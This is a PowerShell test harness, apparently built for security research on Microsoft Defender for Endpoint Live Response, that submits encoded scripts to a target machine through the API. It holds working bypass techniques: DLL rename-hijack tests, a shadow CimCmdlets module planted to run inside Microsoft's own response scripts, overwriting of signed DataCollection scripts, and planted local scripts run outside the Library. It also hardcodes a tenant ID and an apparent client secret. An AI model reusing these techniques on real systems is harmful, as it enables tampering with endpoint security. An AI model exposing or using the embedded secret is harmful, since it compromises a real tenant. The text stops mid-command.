#Requires -Version 5.1
<#
.SYNOPSIS
    MDE Live Response — Expansion Bypass Tests
.DESCRIPTION
    Tests every vector that could enable direct command execution
    WITHOUT Library upload, or bypass LR sandbox restrictions.
    Based on RE findings from v4 mega stress: RunPsScript.dll internals,
    DataCollection scripts, transcript mechanism, Downloads directory.
.NOTES
    Authorized security research only. Responsible disclosure to MSRC.
#>
param(
    [string]$PrimaryTarget = 'ws1',
    [string]$ResultsDir = "$PSScriptRoot\results",
    [switch]$SkipUpload
)

$ErrorActionPreference = 'Continue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# ============================================================
# CONFIG
# ============================================================
$Script:TenantId     = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$Script:ClientId     = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$Script:ClientSecret = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'
$Script:TokenUrl     = "https://login.microsoftonline.com/$Script:TenantId/oauth2/v2.0/token"
$Script:BaseUrl      = 'https://api.securitycenter.microsoft.com/api'
$Script:Scope        = 'https://api.securitycenter.microsoft.com/.default'
$Script:ExecDelay    = 15
$Script:PollInterval = 10
$Script:MaxPollTime  = 180
$Script:Token        = $null
$Script:TokenExpiry  = [datetime]::MinValue
$Script:Headers      = $null
$Script:MachineId    = $null
$Script:Results      = [ordered]@{}

Write-Host '============================================================'
Write-Host 'MDE LIVE RESPONSE — EXPANSION BYPASS TESTS'
Write-Host ('START: {0}  Target: {1}' -f (Get-Date -Format 'yyyy-MM-dd HH:mm:ss'), $PrimaryTarget)
Write-Host '============================================================'

# ============================================================
# CORE HELPERS (same as v4)
# ============================================================
function Get-Token {
    $body = @{ grant_type='client_credentials'; client_id=$Script:ClientId; client_secret=$Script:ClientSecret; scope=$Script:Scope }
    $tok = Invoke-RestMethod -Uri $Script:TokenUrl -Method POST -Body $body
    $Script:Token = $tok.access_token
    $Script:TokenExpiry = (Get-Date).AddMinutes(55)
    $Script:Headers = @{ Authorization = "Bearer $($Script:Token)" }
    Write-Host ('TOKEN: {0}' -f (Get-Date -Format 'HH:mm:ss'))
}
function Ensure-Token { if ((Get-Date) -gt $Script:TokenExpiry) { Get-Token } }

function Get-MachineId {
    param([string]$Name)
    Ensure-Token
    $resp = Invoke-RestMethod -Uri "$Script:BaseUrl/machines" -Headers $Script:Headers
    $m = $resp.value | Where-Object { $_.computerDnsName -match $Name } | Select-Object -First 1
    if ($m) { Write-Host "RESOLVED: $Name -> $($m.id)"; return $m.id }
    Write-Host "WARN: Cannot resolve $Name"; return $null
}

function B64 { param([string]$Code); [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($Code)) }

function Submit-LR {
    param([string]$Mid, [array]$Commands, [string]$Comment='exp_bypass')
    $body = @{ Commands=$Commands; Comment=$Comment } | ConvertTo-Json -Depth 10
    $url = "$Script:BaseUrl/machines/$Mid/runliveresponse"
    for ($a = 1; $a -le 5; $a++) {
        Ensure-Token
        try {
            $r = Invoke-RestMethod -Uri $url -Headers $Script:Headers -Method POST -Body $body -ContentType 'application/json'
            return @{ Success=$true; Response=$r; Error=$null }
        } catch {
            $eb = ''; try { $s=$_.Exception.Response.GetResponseStream(); $rd=New-Object System.IO.StreamReader($s); $eb=$rd.ReadToEnd() } catch {}
            if ($eb -match 'ActiveRequestAlreadyExists') {
                try {
                    $acts = Invoke-RestMethod -Uri ("$Script:BaseUrl/machineactions?`$filter=machineId eq '$Mid' and (status eq 'InProgress' or status eq 'Pending')") -Headers $Script:Headers
                    foreach ($act in $acts.value) { try { Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$($act.id)/cancel" -Method POST -Headers $Script:Headers -Body '{"Comment":"exp_cancel"}' -ContentType 'application/json' | Out-Null } catch {} }
                } catch {}
                Start-Sleep ([math]::Pow(2,$a)*10)
            } elseif ($eb -match '429|TooManyRequests') { Start-Sleep 35 }
            elseif ($eb -match '401') { $Script:TokenExpiry=[datetime]::MinValue; Ensure-Token }
            else { return @{ Success=$false; Response=$null; Error="$($_.Exception.Message) BODY=$eb" } }
        }
    }
    return @{ Success=$false; Response=$null; Error='MAX_RETRIES' }
}

function Get-Output {
    param([string]$ActionId)
    Ensure-Token
    $deadline = (Get-Date).AddSeconds($Script:MaxPollTime)
    $finalStatus = 'TIMEOUT'
    while ((Get-Date) -lt $deadline) {
        try {
            $st = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$ActionId" -Headers $Script:Headers
            if ($st.status -in @('Succeeded','Failed','Cancelled','TimeOut')) { $finalStatus = $st.status; break }
        } catch { if ($_.Exception.Message -match '401') { $Script:TokenExpiry=[datetime]::MinValue; Ensure-Token } }
        Start-Sleep $Script:PollInterval
    }
    $output = ''
    if ($finalStatus -in @('Succeeded','Failed')) {
        try {
            $dl = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$ActionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $Script:Headers
            $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
            if ($raw -is [byte[]]) { $raw = [Text.Encoding]::UTF8.GetString($raw) }
            if ($raw.Length -gt 20 -and $raw[0] -eq '{') {
                $p = $raw | ConvertFrom-Json
                $output = $p.script_output -replace '\\n',"`n" -replace '\\u0000',''
                if ($p.script_errors) { $output += "`nERRORS: $($p.script_errors)" }
            } else { $output = $raw }
        } catch { $output = "FETCH_ERR: $($_.Exception.Message)" }
    }
    return @{ Status=$finalStatus; Output=($output -replace '\x00','') }
}

function Rec { param([string]$Id,[string]$Status,[string]$Output); $Script:Results[$Id] = @{ Status=$Status; Timestamp=(Get-Date -Format 'HH:mm:ss'); Output=$Output } }

function Run-B64 {
    param([string]$Id, [string]$Code, [string]$Must='')
    $enc = B64 $Code
    Write-Host ('[{0}] B64={1}KB' -f $Id, [math]::Round($enc.Length/1024,1))
    $cmd = @{ type='RunScript'; params=@(@{key='ScriptName';value='executor_b64.ps1'},@{key='Args';value=$enc}) }
    $sub = Submit-LR -Mid $Script:MachineId -Commands @($cmd) -Comment "exp_$Id"
    if (-not $sub.Success) { Rec $Id 'SUBMIT_FAIL' $sub.Error; Write-Host "[$Id] SUBMIT_FAIL"; return }
    $r = Get-Output $sub.Response.id
    $st = $r.Status
    if ($Must -and $r.Output -match $Must) { $st = 'PASS' }
    elseif ($Must -and $r.Status -eq 'Succeeded') { $st = 'FAIL_VALIDATE' }
    Rec $Id $st $r.Output; Write-Host "[$Id] $st"
    Start-Sleep $Script:ExecDelay
}

function Run-ApiOnly {
    param([string]$Id, [hashtable]$Body)
    Ensure-Token
    $url = "$Script:BaseUrl/machines/$($Script:MachineId)/runliveresponse"
    try {
        $r = Invoke-RestMethod -Uri $url -Headers $Script:Headers -Method POST -Body ($Body|ConvertTo-Json -Depth 10) -ContentType 'application/json'
        Start-Sleep 2
        try { Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$($r.id)/cancel" -Method POST -Headers $Script:Headers -Body '{"Comment":"exp_apionly"}' -ContentType 'application/json' | Out-Null } catch {}
        Rec $Id 'ACCEPTED' "ActionId=$($r.id)"; Write-Host "[$Id] ACCEPTED"
    } catch {
        $eb=''; try { $s=$_.Exception.Response.GetResponseStream(); $rd=New-Object System.IO.StreamReader($s); $eb=$rd.ReadToEnd() } catch {}
        Rec $Id 'REJECTED' "$($_.Exception.Message)|$eb"; Write-Host "[$Id] REJECTED"
    }
    Start-Sleep 10
}

function Run-Stub {
    param([string]$Id, [string]$Script, [string]$Args='', [string]$Must='')
    $cmd = @{ type='RunScript'; params=@(@{key='ScriptName';value=$Script}) }
    if ($Args) { $cmd.params += @{key='Args';value=$Args} }
    $sub = Submit-LR -Mid $Script:MachineId -Commands @($cmd) -Comment "exp_$Id"
    if (-not $sub.Success) { Rec $Id 'SUBMIT_FAIL' $sub.Error; Write-Host "[$Id] SUBMIT_FAIL"; return }
    $r = Get-Output $sub.Response.id
    $st = $r.Status
    if ($Must -and $r.Output -match $Must) { $st = 'PASS' }
    elseif ($Must -and $r.Status -eq 'Succeeded') { $st = 'FAIL_VALIDATE' }
    Rec $Id $st $r.Output; Write-Host "[$Id] $st"
    Start-Sleep $Script:ExecDelay
}

# ============================================================
# SECTION A: RUNPSSCRIPT.DLL DEEP ANALYSIS
# How does the execution engine work internally?
# ============================================================
function Test-SectionA {
    Write-Host "`n================================================================"
    Write-Host 'SECTION A: RUNPSSCRIPT.DLL INTERNALS'
    Write-Host '================================================================'

    # A.01 — Comprehensive string dump: path resolution, hash validation, signature checking
    Run-B64 'A01_dll_strings' @'
$dllPath = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
$bytes = [IO.File]::ReadAllBytes($dllPath)
$ascii = [Text.Encoding]::ASCII.GetString($bytes)
$utf16 = [Text.Encoding]::Unicode.GetString($bytes)

# PATH RESOLUTION — how does it find scripts?
$pathPatterns = @('Downloads','DataCollection','Library','PSScript_','\\Downloads\\','\\DataCollection\\',
    'FindFile','SearchPath','GetFullPath','CreateFile','ReadFile','file was not found',
    'not found in the library','ScriptName','FileName','FilePath')
Write-Output "=== PATH_RESOLUTION ==="
foreach ($p in $pathPatterns) {
    $m = [regex]::Matches($ascii, [regex]::Escape($p), 'IgnoreCase')
    $m2 = [regex]::Matches($utf16, [regex]::Escape($p), 'IgnoreCase')
    $total = $m.Count + $m2.Count
    if ($total -gt 0) {
        Write-Output "  $p = ${total}x"
        # Context around first ASCII match
        if ($m.Count -gt 0) {
            $idx = $m[0].Index
            $s = [Math]::Max(0,$idx-40); $e = [Math]::Min($ascii.Length,$idx+$p.Length+60)
            $ctx = ($ascii.Substring($s,$e-$s)) -replace '[^\x20-\x7E]','.'
            Write-Output "    ASCII_CTX: $ctx"
        }
    }
}

# HASH/INTEGRITY — does it validate script content?
$hashPatterns = @('SHA256','SHA1','MD5','ComputeHash','GetFileHash','HashAlgorithm',
    'Verify','Integrity','Checksum','CryptHashData','BCryptHash','ValidateHash')
Write-Output "=== HASH_VALIDATION ==="
$hashFound = $false
foreach ($p in $hashPatterns) {
    $m = [regex]::Matches($ascii, [regex]::Escape($p), 'IgnoreCase')
    $m2 = [regex]::Matches($utf16, [regex]::Escape($p), 'IgnoreCase')
    if (($m.Count + $m2.Count) -gt 0) {
        Write-Output "  $p = $($m.Count + $m2.Count)x"
        $hashFound = $true
    }
}
if (-not $hashFound) { Write-Output "  NONE_FOUND -- NO HASH VALIDATION IN DLL" }

# SIGNATURE — does it check Authenticode?
$sigPatterns = @('Authenticode','WinVerifyTrust','SignatureStatus','Certificate',
    'CryptQueryObject','SignedCms','AllSigned','Signature','WTHelperProvData')
Write-Output "=== SIGNATURE_CHECK ==="
$sigFound = $false
foreach ($p in $sigPatterns) {
    $m = [regex]::Matches($ascii, [regex]::Escape($p), 'IgnoreCase')
    $m2 = [regex]::Matches($utf16, [regex]::Escape($p), 'IgnoreCase')
    if (($m.Count + $m2.Count) -gt 0) {
        Write-Output "  $p = $($m.Count + $m2.Count)x"
        $sigFound = $true
    }
}
if (-not $sigFound) { Write-Output "  NONE_FOUND -- NO SIGNATURE VALIDATION IN DLL" }

# AMSI — how is it integrated?
$amsiPatterns = @('AmsiInitialize','AmsiOpenSession','AmsiScanBuffer','AmsiScanString',
    'AmsiClose','AmsiUninitialize','amsi.dll','AmsiContext','AMSI_RESULT')
Write-Output "=== AMSI_INTEGRATION ==="
foreach ($p in $amsiPatterns) {
    $m = [regex]::Matches($ascii, [regex]::Escape($p), 'IgnoreCase')
    $m2 = [regex]::Matches($utf16, [regex]::Escape($p), 'IgnoreCase')
    if (($m.Count + $m2.Count) -gt 0) { Write-Output "  $p = $($m.Count + $m2.Count)x" }
}

# TRANSCRIPT — how does it construct the wrapper?
$transcriptPatterns = @('Start-Transcript','Stop-Transcript','PSScript_Transcript',
    'PSScriptOutputs','Upload Transcript','transcript','TranscriptPath')
Write-Output "=== TRANSCRIPT_MECHANISM ==="
foreach ($p in $transcriptPatterns) {
    $m = [regex]::Matches($ascii, [regex]::Escape($p), 'IgnoreCase')
    $m2 = [regex]::Matches($utf16, [regex]::Escape($p), 'IgnoreCase')
    if (($m.Count + $m2.Count) -gt 0) {
        Write-Output "  $p = $($m.Count + $m2.Count)x"
        if ($m.Count -gt 0) {
            $idx=$m[0].Index; $s=[Math]::Max(0,$idx-50); $e=[Math]::Min($ascii.Length,$idx+$p.Length+80)
            $ctx=($ascii.Substring($s,$e-$s)) -replace '[^\x20-\x7E]','.'
            Write-Output "    CTX: $ctx"
        }
    }
}

# COMMAND LINE TEMPLATE — find the wrapper format string
Write-Output "=== WRAPPER_TEMPLATE ==="
$wrapperPatterns = @('ExecutionPolicy','NoProfile','NonInteractive','chcp 65001',
    'LanguageMode','FullLanguage','ConstrainedLanguage','OutputEncoding',
    'command.*&.*{','PSScript_')
foreach ($p in $wrapperPatterns) {
    $m = [regex]::Matches($ascii, $p, 'IgnoreCase')
    $m2 = [regex]::Matches($utf16, $p, 'IgnoreCase')
    if (($m.Count + $m2.Count) -gt 0) { Write-Output "  $p = $($m.Count + $m2.Count)x" }
}
'@ -Must 'PATH_RESOLUTION'

    # A.02 — Can we write/rename/lock-test RunPsScript.dll?
    Run-B64 'A02_dll_writability' @'
$dllPath = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
$hash = (Get-FileHash $dllPath -Algorithm SHA256).Hash
Write-Output "DLL_SHA256=$hash"
Write-Output "DLL_SIZE=$((Get-Item $dllPath).Length)"

# Can we get a write handle? (will fail if locked by SenseIR)
try {
    $stream = [IO.File]::Open($dllPath, 'Open', 'ReadWrite', 'ReadWrite')
    Write-Output "DLL_WRITE_HANDLE=SUCCESS"
    $stream.Close()
} catch { Write-Output "DLL_WRITE_HANDLE=LOCKED:$($_.Exception.Message)" }

# Can we rename? (DLL hijack: rename original, place modified copy)
try {
    $backup = "$dllPath.exp_test"
    [IO.File]::Move($dllPath, $backup)
    Write-Output "DLL_RENAME=SUCCESS"
    [IO.File]::Move($backup, $dllPath)
    Write-Output "DLL_RESTORE=SUCCESS"
} catch {
    Write-Output "DLL_RENAME=FAIL:$($_.Exception.Message)"
    if (Test-Path "$dllPath.exp_test") { try { [IO.File]::Move("$dllPath.exp_test", $dllPath) } catch {} }
}

# Can we copy for offline analysis?
try {
    Copy-Item $dllPath "$env:TEMP\rps_copy.dll" -Force
    Write-Output "DLL_COPY=SUCCESS"
    Remove-Item "$env:TEMP\rps_copy.dll" -Force
} catch { Write-Output "DLL_COPY=FAIL:$($_.Exception.Message)" }

# What share modes does SenseIR use?
$sense = Get-Process SenseIR -ErrorAction SilentlyContinue | Select-Object -First 1
if ($sense) {
    $mods = $sense.Modules | Where-Object { $_.ModuleName -match 'RunPs|Sense' }
    foreach ($m in $mods) { Write-Output "SENSE_MODULE=$($m.ModuleName)|SIZE=$($m.ModuleMemorySize)" }
}
'@ -Must 'DLL_'
}

# ============================================================
# SECTION B: MODULE PATH HIJACKING
# Can we plant malicious modules that DataCollection scripts load?
# ============================================================
function Test-SectionB {
    Write-Host "`n================================================================"
    Write-Host 'SECTION B: MODULE PATH HIJACKING'
    Write-Host '================================================================'

    # B.01 — Check write access to every PSModulePath directory
    Run-B64 'B01_modpath_write' @'
$paths = ($env:PSModulePath -split ';') | Where-Object { $_ }
Write-Output "MODPATH_COUNT=$($paths.Count)"
foreach ($p in $paths) {
    $exists = Test-Path $p
    $canWrite = $false
    $fileCount = 0
    if ($exists) {
        $fileCount = (Get-ChildItem $p -ErrorAction SilentlyContinue).Count
        try {
            $tf = Join-Path $p "exp_modwrite_$PID.tmp"
            [IO.File]::WriteAllText($tf, "test")
            Remove-Item $tf -Force
            $canWrite = $true
        } catch {}
    }
    Write-Output "MODPATH=$p|EXISTS=$exists|WRITE=$canWrite|FILES=$fileCount"
}
'@ -Must 'MODPATH='

    # B.02 — Where do CimCmdlets/Utility/Management modules actually live?
    Run-B64 'B02_module_locations' @'
$targets = @('CimCmdlets','Microsoft.PowerShell.Utility','Microsoft.PowerShell.Management','NetConnection','NetTCPIP')
foreach ($mod in $targets) {
    $available = Get-Module $mod -ListAvailable -ErrorAction SilentlyContinue
    if ($available) {
        foreach ($m in $available) {
            Write-Output "MODULE=$mod|PATH=$($m.Path)|TYPE=$($m.ModuleType)|VER=$($m.Version)"
        }
    } else {
        Write-Output "MODULE=$mod|NOT_FOUND_ON_DISK"
    }
}
# Check: if CimCmdlets is a built-in (binary) module, can we shadow it?
# PowerShell resolves PSModulePath FIRST, then built-ins
# A script module (.psm1) in PSModulePath takes priority over binary (.dll) built-in
Write-Output "PS_HOME=$PSHOME"
Write-Output "MODULE_ANALYSIS_CACHE=$env:PSModuleAnalysisCachePath"
'@ -Must 'MODULE='

    # B.03 — PROOF: Create a shadow module, verify it loads INSTEAD of real one
    # This creates CimCmdlets.psm1 in PSModulePath, imports it, checks which loaded
    $b03Code = '$targetModPath = ($env:PSModulePath -split '';'')[0]' + "`n" +
        'Write-Output "TARGET_MODPATH=$targetModPath"' + "`n" +
        '$testDir = Join-Path $targetModPath "Exp_TestModule"' + "`n" +
        'try {' + "`n" +
        '    New-Item -Path $testDir -ItemType Directory -Force | Out-Null' + "`n" +
        '    $manifest = "@{ ModuleVersion=''99.0.0''; RootModule=''Exp_TestModule.psm1''; FunctionsToExport=@(''Get-ExpTestResult'') }"' + "`n" +
        '    $moduleCode = ''function Get-ExpTestResult { return "SHADOW_MODULE_LOADED=TRUE" }''' + "`n" +
        '    Set-Content (Join-Path $testDir "Exp_TestModule.psd1") $manifest' + "`n" +
        '    Set-Content (Join-Path $testDir "Exp_TestModule.psm1") $moduleCode' + "`n" +
        '    Write-Output "SHADOW_CREATED=$testDir"' + "`n" +
        '    Import-Module Exp_TestModule -Force' + "`n" +
        '    $result = Get-ExpTestResult' + "`n" +
        '    Write-Output "SHADOW_RESULT=$result"' + "`n" +
        '    Remove-Module Exp_TestModule -Force -ErrorAction SilentlyContinue' + "`n" +
        '    Remove-Item $testDir -Recurse -Force' + "`n" +
        '    Write-Output "SHADOW_CLEANUP=OK"' + "`n" +
        '} catch {' + "`n" +
        '    Write-Output "SHADOW_FAIL=$($_.Exception.Message)"' + "`n" +
        '    try { Remove-Item $testDir -Recurse -Force -ErrorAction SilentlyContinue } catch {}' + "`n" +
        '}'
    Run-B64 'B03_module_shadow_test' $b03Code -Must 'SHADOW_'

    # B.04 — THE CRITICAL TEST: Can we shadow CimCmdlets specifically?
    # DataCollection scripts do: Remove-Module * ; Import-Module CimCmdlets
    # If our shadow loads, we execute when THEIR script runs Import-Module
    $b04Code = '$targetModPath = ($env:PSModulePath -split '';'')[0]' + "`n" +
        '$cimDir = Join-Path $targetModPath "CimCmdlets"' + "`n" +
        '$preExists = Test-Path $cimDir' + "`n" +
        'Write-Output "CIM_SHADOW_PATH=$cimDir"' + "`n" +
        'Write-Output "CIM_PRE_EXISTS=$preExists"' + "`n" +
        '$realCim = Get-Module CimCmdlets -ListAvailable | Select-Object -First 1' + "`n" +
        'Write-Output "CIM_REAL_PATH=$($realCim.Path)"' + "`n" +
        'Write-Output "CIM_REAL_TYPE=$($realCim.ModuleType)"' + "`n" +
        'Write-Output "CIM_REAL_VER=$($realCim.Version)"' + "`n" +
        'try {' + "`n" +
        '    New-Item -Path $cimDir -ItemType Directory -Force | Out-Null' + "`n" +
        '    Write-Output "CIM_DIR_CREATE=SUCCESS"' + "`n" +
        '    $proxyModule = ''$shadowMarker = "CIM_SHADOW_EXECUTED=TRUE PID=$PID USER=$(whoami)"'' + [char]10 + ''$shadowMarker | Out-File "$env:TEMP\cim_shadow_proof.txt" -Force'' + [char]10 + ''$realPath = "$PSHOME\Modules\CimCmdlets\CimCmdlets.psd1"'' + [char]10 + ''if (Test-Path $realPath) { Import-Module $realPath -Force -Global }''' + "`n" +
        '    $proxyManifest = "@{ ModuleVersion=''99.0.0''; RootModule=''CimCmdlets.psm1'' }"' + "`n" +
        '    Set-Content (Join-Path $cimDir "CimCmdlets.psm1") $proxyModule' + "`n" +
        '    Set-Content (Join-Path $cimDir "CimCmdlets.psd1") $proxyManifest' + "`n" +
        '    Write-Output "CIM_SHADOW_WRITTEN=SUCCESS"' + "`n" +
        '    Get-Module | ForEach-Object { Remove-Module $_.Name -Force -ErrorAction SilentlyContinue }' + "`n" +
        '    $PSModuleAutoloadingPreference = ''none''' + "`n" +
        '    Import-Module CimCmdlets -Force' + "`n" +
        '    Write-Output "CIM_IMPORT_DONE=TRUE"' + "`n" +
        '    $proof = Get-Content "$env:TEMP\cim_shadow_proof.txt" -ErrorAction SilentlyContinue' + "`n" +
        '    Write-Output "CIM_SHADOW_PROOF=$proof"' + "`n" +
        '    $loaded = Get-Module CimCmdlets' + "`n" +
        '    Write-Output "CIM_LOADED_VER=$($loaded.Version)"' + "`n" +
        '    Write-Output "CIM_LOADED_PATH=$($loaded.Path)"' + "`n" +
        '    Remove-Module CimCmdlets -Force -ErrorAction SilentlyContinue' + "`n" +
        '    Remove-Item $cimDir -Recurse -Force' + "`n" +
        '    Remove-Item "$env:TEMP\cim_shadow_proof.txt" -Force -ErrorAction SilentlyContinue' + "`n" +
        '    Write-Output "CIM_CLEANUP=OK"' + "`n" +
        '} catch {' + "`n" +
        '    Write-Output "CIM_SHADOW_FAIL=$($_.Exception.Message)"' + "`n" +
        '    try { Remove-Item $cimDir -Recurse -Force -ErrorAction SilentlyContinue } catch {}' + "`n" +
        '}'
    Run-B64 'B04_cimcmdlets_shadow' $b04Code -Must 'CIM_SHADOW'
}

# ============================================================
# SECTION C: DATACOLLECTION SCRIPT ANALYSIS & HIJACKING
# Can we overwrite MDE's own response scripts?
# ============================================================
function Test-SectionC {
    Write-Host "`n================================================================"
    Write-Host 'SECTION C: DATACOLLECTION SCRIPT HIJACKING'
    Write-Host '================================================================'

    # C.01 — Full analysis of DataCollection scripts: signatures, ACLs, lock status
    Run-B64 'C01_dc_script_analysis' @'
$dcBase = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\DataCollection"
$scripts = Get-ChildItem $dcBase -Recurse -Filter "*.ps1" -ErrorAction SilentlyContinue

Write-Output "DC_TOTAL=$($scripts.Count)"

foreach ($s in ($scripts | Sort-Object Length -Descending | Select-Object -First 5)) {
    Write-Output "=== $($s.Name) SIZE=$($s.Length) ==="

    # Authenticode signature check
    $sig = Get-AuthenticodeSignature $s.FullName -ErrorAction SilentlyContinue
    Write-Output "  SIG_STATUS=$($sig.Status)"
    if ($sig.SignerCertificate) {
        Write-Output "  SIG_SUBJECT=$($sig.SignerCertificate.Subject)"
        Write-Output "  SIG_ISSUER=$($sig.SignerCertificate.Issuer)"
        Write-Output "  SIG_THUMBPRINT=$($sig.SignerCertificate.Thumbprint)"
    }

    # File ACL
    try {
        $acl = Get-Acl $s.FullName
        Write-Output "  ACL_OWNER=$($acl.Owner)"
        foreach ($a in ($acl.Access | Select-Object -First 3)) {
            Write-Output "  ACL=$($a.IdentityReference)|$($a.FileSystemRights)|$($a.AccessControlType)"
        }
    } catch {}

    # Lock status
    try {
        $stream = [IO.File]::Open($s.FullName, 'Open', 'ReadWrite', 'None')
        Write-Output "  LOCKED=False"
        $stream.Close()
    } catch { Write-Output "  LOCKED=True" }

    # Script name/purpose from first functional line
    $lines = Get-Content $s.FullName -TotalCount 20 -ErrorAction SilentlyContinue
    $funcLine = $lines | Where-Object { $_ -match '^\s*(function|param|\$Script|\[string\])' } | Select-Object -First 1
    if ($funcLine) { Write-Output "  PURPOSE=$($funcLine.Trim())" }

    # What modules does it import?
    $imports = $lines | Where-Object { $_ -match 'Import-Module' }
    foreach ($imp in $imports) { Write-Output "  IMPORTS=$($imp.Trim())" }
}
'@ -Must 'DC_TOTAL'

    # C.02 — Can we overwrite a DataCollection script? (write + restore test)
    Run-B64 'C02_dc_overwrite' @'
$dcBase = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\DataCollection"
$target = Get-ChildItem $dcBase -Recurse -Filter "*.ps1" -ErrorAction SilentlyContinue |
    Sort-Object Length | Select-Object -First 1  # Pick smallest for safety

if (-not $target) { Write-Output "DC_NO_SCRIPTS"; return }
Write-Output "DC_TARGET=$($target.Name) SIZE=$($target.Length)"

$original = Get-Content $target.FullName -Raw
$origHash = (Get-FileHash $target.FullName -Algorithm SHA256).Hash
Write-Output "DC_ORIGINAL_HASH=$origHash"

# Attempt overwrite
try {
    $payload = "Write-Output 'DC_HIJACKED=TRUE'" + "`r`n" + $original
    Set-Content $target.FullName $payload -Force
    $newHash = (Get-FileHash $target.FullName -Algorithm SHA256).Hash
    Write-Output "DC_OVERWRITE=SUCCESS"
    Write-Output "DC_NEW_HASH=$newHash"

    # Check: did signature break?
    $sig = Get-AuthenticodeSignature $target.FullName
    Write-Output "DC_SIG_AFTER_OVERWRITE=$($sig.Status)"

    # RESTORE IMMEDIATELY
    Set-Content $target.FullName $original -Force -NoNewline
    $restoredHash = (Get-FileHash $target.FullName -Algorithm SHA256).Hash
    Write-Output "DC_RESTORE=SUCCESS"
    Write-Output "DC_RESTORED_HASH=$restoredHash"
    Write-Output "DC_HASH_MATCH=$($origHash -eq $restoredHash)"
} catch {
    Write-Output "DC_OVERWRITE=FAIL:$($_.Exception.Message)"
    # Try to restore anyway
    try { Set-Content $target.FullName $original -Force -NoNewline } catch {}
}
'@ -Must 'DC_OVERWRITE'

    # C.03 — Dot-source a DataCollection script: inherit Microsoft's functions
    Run-B64 'C03_dc_dotsource' @'
$dcBase = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\DataCollection"
# Pick the largest script (most functions)
$target = Get-ChildItem $dcBase -Recurse -Filter "*.ps1" -ErrorAction SilentlyContinue |
    Sort-Object Length -Descending | Select-Object -First 1

Write-Output "DC_DOTSOURCE=$($target.Name) SIZE=$($target.Length)"

# Count functions BEFORE dot-sourcing
$funcsBefore = (Get-Command -Type Function).Count

# Dot-source it
try {
    . $target.FullName
    Write-Output "DC_DOTSOURCE_STATUS=SUCCESS"

    # Count functions AFTER
    $funcsAfter = (Get-Command -Type Function).Count
    $newFuncs = $funcsAfter - $funcsBefore
    Write-Output "DC_NEW_FUNCTIONS=$newFuncs"

    # List all new functions
    $allFuncs = Get-Command -Type Function | Where-Object { $_.Source -eq '' -or $_.Source -eq $null }
    foreach ($f in ($allFuncs | Select-Object -First 30)) {
        Write-Output "DC_FUNC=$($f.Name)"
    }
} catch {
    Write-Output "DC_DOTSOURCE_STATUS=FAIL:$($_.Exception.Message)"
}
'@ -Must 'DC_DOTSOURCE'
}

# ============================================================
# SECTION D: LOCAL SCRIPT EXECUTION (.\prefix bypass)
# Can we execute scripts from Downloads WITHOUT Library?
# ============================================================
function Test-SectionD {
    Write-Host "`n================================================================"
    Write-Host 'SECTION D: LOCAL SCRIPT EXECUTION BYPASS'
    Write-Host '================================================================'

    # D.01 — Plant a script in Downloads via B64 executor
    $d01Code = '$dlDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"' + "`n" +
        '$scriptPath = Join-Path $dlDir "exp_local_probe.ps1"' + "`n" +
        '$lines = @("param([string]`$Tag=''NOTAG'')","Write-Output ""LOCAL_EXEC=SUCCESS""","Write-Output ""LOCAL_TAG=`$Tag""","Write-Output ""LOCAL_USER=`$(whoami)""","Write-Output ""LOCAL_PID=`$PID""","Write-Output ""LOCAL_SOURCE=DOWNLOADS_DIR_NOT_LIBRARY""")' + "`n" +
        '$lines | Set-Content $scriptPath -Force' + "`n" +
        'Write-Output "PLANTED=$scriptPath"' + "`n" +
        'Write-Output "PLANTED_SIZE=$((Get-Item $scriptPath).Length)"' + "`n" +
        'Write-Output "PLANTED_EXISTS=$(Test-Path $scriptPath)"'
    Run-B64 'D01_plant_script' $d01Code -Must 'PLANTED='

    Start-Sleep 5

    # D.02 — THE KEY TEST: Execute planted script via .\prefix
    # If this works, we bypass Library entirely
    Run-Stub 'D02_exec_dot_prefix' -Script '.\exp_local_probe.ps1' -Args 'DOT_PREFIX' -Must 'LOCAL_EXEC=SUCCESS'

    # D.03 — Try bare name (no prefix) — does it resolve to local Downloads?
    Run-Stub 'D03_exec_bare_name' -Script 'exp_local_probe.ps1' -Args 'BARE_NAME' -Must 'LOCAL_EXEC=SUCCESS'

    # D.04 — Try existing file from prior sessions
    Run-Stub 'D04_exec_existing' -Script '.\larabond_runner.ps1' -Must '.'

    # D.05 — Verify working directory IS Downloads
    Run-B64 'D05_working_dir' @'
Write-Output "CWD=$(Get-Location)"
Write-Output "IO_CWD=$([IO.Directory]::GetCurrentDirectory())"
Write-Output "PS_CWD=$PWD"
# List what scripts exist locally
$local = Get-ChildItem "." -Filter "*.ps1" -ErrorAction SilentlyContinue
Write-Output "LOCAL_PS1_COUNT=$($local.Count)"
foreach ($f in ($local | Select-Object -First 10)) {
    Write-Output "LOCAL_FILE=$($f.Name) SIZE=$($f.Length)"
}
'@ -Must 'CWD='

    # D.06 — PutFile with FileUri (undocumented parameter discovered in S3A)
    $body_fileuri = @{
        Comment = 'exp_putfile_fileuri'
        Commands = @(
            @{
                type = 'PutFile'
                params = @(
                    @{ key = 'FileName'; value = 'exp_putfile_test.ps1' },
                    @{ key = 'FileUri'; value = 'https://raw.githubusercontent.com/PowerShell/PowerShell/master/LICENSE.txt' }
                )
            }
        )
    }
    Run-ApiOnly 'D06_putfile_fileuri' $body_fileuri

    # D.07 — If PutFile FileUri worked, chain it with RunScript
    $body_chain = @{
        Comment = 'exp_putfile_chain'
        Commands = @(
            @{
                type = 'PutFile'
                params = @(
                    @{ key = 'FileName'; value = 'exp_putfile_test.ps1' },
